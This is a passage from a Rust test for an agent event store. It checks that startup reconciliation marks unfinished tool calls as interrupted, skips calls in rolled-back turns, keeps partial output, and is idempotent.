                &thread.id,
                Some(&turn.id),
                DurableEvent::ToolCallStarted {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    call_id: "call_updated_done".to_string(),
                    title: "Updated done".to_string(),
                    tool_kind: "execute".to_string(),
                    raw_input: serde_json::json!({}),
                    parent_call_id: None,
                },
            )
            .await,
        "start updated-done call",
    );
    ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::ToolCallUpdated {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    call_id: "call_updated_done".to_string(),
                    status: "completed".to_string(),
                    title: None,
                    output: Some("done".to_string()),
                    raw_output: None,
                    images: Vec::new(),
                },
            )
            .await,
        "update call to completed",
    );

    // 3. Started without any update or finish (e.g. backgrounded watch command before handoff).
    ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::ToolCallStarted {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    call_id: "call_open_started".to_string(),
                    title: "gh run watch".to_string(),
                    tool_kind: "execute".to_string(),
                    raw_input: serde_json::json!({"command": "gh run watch 123"}),
                    parent_call_id: None,
                },
            )
            .await,
        "start open call",
    );

    // 4. Started + in_progress update with partial output -> closed while preserving output.
    ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::ToolCallStarted {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    call_id: "call_open_in_progress".to_string(),
                    title: "tail log".to_string(),
                    tool_kind: "execute".to_string(),
                    raw_input: serde_json::json!({}),
                    parent_call_id: None,
                },
            )
            .await,
        "start in_progress call",
    );
    ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::ToolCallUpdated {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    call_id: "call_open_in_progress".to_string(),
                    status: "in_progress".to_string(),
                    title: None,
                    output: Some("partial log".to_string()),
                    raw_output: None,
                    images: Vec::new(),
                },
            )
            .await,
        "update in_progress call",
    );

    // 5. Open call in a superseded (rolled-back) turn -> skipped.
    let rolled_back_turn = ok_or_panic(store.create_turn(&thread.id).await, "create turn 2");
    ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&rolled_back_turn.id),
                DurableEvent::ToolCallStarted {
                    thread_id: thread.id.clone(),
                    turn_id: rolled_back_turn.id.clone(),
                    call_id: "call_superseded".to_string(),
                    title: "Superseded".to_string(),
                    tool_kind: "execute".to_string(),
                    raw_input: serde_json::json!({}),
                    parent_call_id: None,
                },
            )
            .await,
        "start superseded call",
    );
    ok_or_panic(
        store
            .finish_turn(
                &rolled_back_turn.id,
                TurnStatus::Superseded,
                None,
                None,
                None,
            )
            .await,
        "supersede turn 2",
    );

    let report = ok_or_panic(reconcile_on_startup(&store).await, "reconcile");
    assert_eq!(report.interrupted_tool_calls, 2);

    let sub = ok_or_panic(store.subscribe_thread(&thread.id, 0).await, "subscribe");
    let finished: Vec<(String, String, String)> = sub
        .initial
        .events
        .iter()
        .filter_map(|rec| match &rec.event {
            DurableEvent::ToolCallFinished {
                call_id,
                turn_id,
                status,
                ..
            } => Some((call_id.clone(), turn_id.clone(), status.clone())),
            _ => None,
        })
        .collect();
    assert_eq!(
        finished,
        vec![
            (
                "call_finished".to_string(),
                turn.id.clone(),
                "completed".to_string(),
            ),
            (
                "call_open_started".to_string(),
                turn.id.clone(),
                "interrupted".to_string(),
            ),
            (
                "call_open_in_progress".to_string(),
                turn.id.clone(),
                "interrupted".to_string(),
            ),
        ]
    );

    let tool_output = ok_or_panic(
        store
            .read_tool_output(&thread.id, "call_open_in_progress")
            .await,
        "read_tool_output",
    );
    assert!(tool_output.found);
    assert_eq!(tool_output.output.as_deref(), Some("partial log"));

    // Second startup reconciliation is a no-op.
    let second_report = ok_or_panic(reconcile_on_startup(&store).await, "second reconcile");
    assert_eq!(second_report.interrupted_tool_calls, 0);

    db.close().await;
}
